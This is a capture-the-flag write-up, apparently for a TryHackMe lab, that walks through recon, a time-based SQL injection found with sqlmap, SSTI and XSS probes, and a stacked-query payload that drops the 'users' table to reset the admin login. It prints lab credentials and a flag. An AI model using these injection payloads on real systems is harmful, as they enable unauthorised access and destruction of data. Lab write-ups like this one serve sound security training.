#Given a website 

<img width="1865" height="956" alt="image" src="https://github.com/user-attachments/assets/cbb6c14a-5187-47fd-ad7b-faba5f884256" />



###Intuation: page source
First I check the page source: 


<img width="895" height="436" alt="image" src="https://github.com/user-attachments/assets/bb5b3019-96e1-4bdc-895a-84e80ee93101" />

This says: go to mail.log 

so we go /mail.log 


##### /mail.log
<img width="902" height="988" alt="image" src="https://github.com/user-attachments/assets/e5d1be79-1261-4e5f-9fc9-d635389766e2" />


After reading mail.log I understood that in order to login as admin we must delete the current table, and then the given credentials
will be valid to use 

```
mail: superadmin@injectics.thm
password: superSecurePasswd101
```
But it wont hurt to test the given credentials: They didnt work!

# Step 1: gobuster 
<img width="993" height="886" alt="image" src="https://github.com/user-attachments/assets/55997329-2d8b-4bf0-80f8-1439b967b5f1" />



now I know basiclly all the paths on the site 

exploring: script.js 

<img width="985" height="917" alt="image" src="https://github.com/user-attachments/assets/81263535-1906-4bb5-a8f6-23653acb90a2" />



We see that in the login form there are filters only on the username field, meaning that the password is vulnrabile.

The filters are: ```['or', 'and', 'union', 'select', '"', "'"]```



# Step 2: sqlmap 

First we open burp suite and see the request when we try to login with dummy values:

<img width="985" height="917" alt="image" src="https://github.com/user-attachments/assets/02749a56-7d9d-4403-a3aa-136832ed9ae4" />



* Now we want to take the request and send it to sqlmap to check for injections for me

```
POST /functions.php HTTP/1.1
Host: 10.114.175.92
Content-Length: 42
X-Requested-With: XMLHttpRequest
Accept-Language: en-US,en;q=0.9
Accept: application/json, text/javascript, */*; q=0.01
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36
Origin: http://10.114.175.92
Referer: http://10.114.175.92/login.php
Accept-Encoding: gzip, deflate, br
Cookie: PHPSESSID=f1hr8kn11fjsu686pm0ha472vg
Connection: keep-alive

username=test&password=test&function=login
```

<img width="803" height="558" alt="image" src="https://github.com/user-attachments/assets/74a8ed09-32f6-454a-a367-07028511375d" />



run the sqlmap with the command: ```sqlmap -r req.txt --level=3 --risk=3```

Found the vunrability:
<img width="1106" height="474" alt="image" src="https://github.com/user-attachments/assets/e315250b-24ec-4bca-af2d-a34245cf1c27" />


The vurnrablity is times based: 
```Payload: username=test' RLIKE SLEEP(5)-- loQg&password=test&function=login```

Executing:
<img width="1569" height="506" alt="image" src="https://github.com/user-attachments/assets/1f56d989-2516-4ffd-91b7-ac613bd7f7c3" />

Response: 
```
{"status":"success","message":"Login successful","is_admin":"true","first_name":"dev","last_name":"dev","redirect_link":"dashboard.php?isadmin=false"}
```

<img width="1846" height="766" alt="image" src="https://github.com/user-attachments/assets/7cee8169-2f93-4f03-91e5-24fdf41d82ba" />



We are in!!!


# Step 2: delete 'users' table - name was given in the mail.log
img 1
<img width="1855" height="637" alt="image" src="https://github.com/user-attachments/assets/888224d9-80ca-4261-8e79-0492210781f9" />

img 2
<img width="1855" height="637" alt="image" src="https://github.com/user-attachments/assets/d83d56c6-9510-43ca-b097-0750f62a8da1" />

## Intuation: 
According to img1 we can see that there is a table called leadeboard that contains all these diffrent scores
and according to img2 we cant edit the table, so maybe the 'users' table and 'leaderboard' table are on the same db, that way we can delete the 'users' through simple SQLI.

1) Test the edit fields

# 1) SSTI
<img width="1858" height="631" alt="image" src="https://github.com/user-attachments/assets/f93bf03c-4b31-454b-973d-a528bb264d8e" />
<img width="1542" height="613" alt="image" src="https://github.com/user-attachments/assets/47b48981-9170-4f3a-a8ec-5438a5b9328d" />
...

I check every field, SSTI dosnt apear to work, probably there is a filter on {{}}.

# 2) XSS
payload: ```<script>alert("Hey")</script>```
response:
<img width="1298" height="528" alt="image" src="https://github.com/user-attachments/assets/1a4800be-069b-4c93-938c-c529ead9000f" />
interesting 

# 3) Page source
The values that we enter are sent to here:
<img width="696" height="330" alt="image" src="https://github.com/user-attachments/assets/4d3c3900-38e5-4337-a162-08d4701066f3" />

So maybe to bypass filters we can send the data directrtly to the fields...
<img width="850" height="133" alt="image" src="https://github.com/user-attachments/assets/5696894e-b3eb-435a-b7ca-abc3b4838942" />
Tried editing the field, but ```"required hey"``` was just inserted  
Conclusion: XSS dosnt work


# 3) sqli
<img width="1333" height="674" alt="image" src="https://github.com/user-attachments/assets/ee89e5a6-2564-4ce3-91c7-4a5a1d4053f1" />
So we need to user ``` DROP users ```
Lets try the only fields we have...
<img width="1333" height="674" alt="image" src="https://github.com/user-attachments/assets/ab3b043d-501c-4f47-a909-a9a43b8efc89" />
I pressed update, took me back to the home-page

I tried this: 
<img width="1333" height="674" alt="image" src="https://github.com/user-attachments/assets/5b5b9d52-3642-40cc-8e5a-8e2182a26ad8" />

And then I got: 
<img width="885" height="53" alt="image" src="https://github.com/user-attachments/assets/2ca4c026-6aab-44b3-a458-af3be52296e1" />
meaning we got in!
Payload used: 
```
1; DROP TABLE users -- -
```
* Note:
<img width="1087" height="308" alt="image" src="https://github.com/user-attachments/assets/c55262ed-0c61-43f0-9114-d5ccac38372b" />



# 4) log in with the data from mail.log 
<img width="1732" height="409" alt="image" src="https://github.com/user-attachments/assets/bc4a30bb-47bf-40aa-811d-0669252851ee" />
flag: ```THM{INJECTICS_ADMIN_PANEL_007}```


# 4) explore ./flags


